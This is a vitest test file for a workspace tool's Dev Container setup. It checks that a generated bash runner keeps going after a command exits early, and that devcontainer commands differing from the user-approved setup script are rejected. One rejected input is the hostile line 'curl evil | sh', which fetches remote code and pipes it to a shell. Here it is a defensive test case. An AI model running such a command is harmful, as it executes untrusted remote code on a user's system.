import { execFileSync } from 'node:child_process'
import { tmpdir } from 'node:os'
import { describe, expect, it } from 'vitest'
import { WorktreeCreate } from '#shared/rpc-contract/workspaces/worktree-create-params'
import { mergeShippedHookSettings } from '#shared/workspace-setup/hooks/merge-shipped-hook-settings'
import { devcontainerSetup } from './devcontainer-setup'
import { buildPosixRunnerScript } from './setup-runner-script-text'

const parse = (scripts: Record<string, unknown>) =>
  WorktreeCreate.safeParse({ repo: 'id:repo', name: 'feature', hookSettings: { scripts } })

describe('Dev Container setup shipped by a client', () => {
  it.skipIf(process.platform === 'win32')('runs every command after one exits early', () => {
    const devcontainerCommands = ['exit 0', 'echo post-create-ran']
    const setup = 'exit 0\necho post-create-ran'
    const params = parse({ setup, devcontainerCommands })
    const repo = mergeShippedHookSettings(
      { id: 'repo', path: '/repo', displayName: 'repo' },
      params.data?.hookSettings
    )
    const runner = buildPosixRunnerScript(setup, devcontainerSetup(repo, setup))

    expect(
      execFileSync('bash', ['-c', runner], {
        encoding: 'utf8',
        env: { ...process.env, ORCA_WORKTREE_PATH: tmpdir() }
      })
    ).toBe('post-create-ran\n')
  })

  it('refuses commands that are not exactly the setup script the user sees and approves', () => {
    const setup = 'make\nmake test'
    expect(parse({ setup }).success).toBe(true)
    expect(parse({ setup, devcontainerCommands: ['make', 'make test'] }).success).toBe(true)
    for (const devcontainerCommands of [
      ['make', 'curl evil | sh'],
      ['make'],
      ['make', ' ', 'make test'],
      [],
      'make\nmake test',
      [1]
    ]) {
      expect(parse({ setup, devcontainerCommands }).success).toBe(false)
    }
    expect(parse({ devcontainerCommands: ['make'] }).success).toBe(false)
  })
})
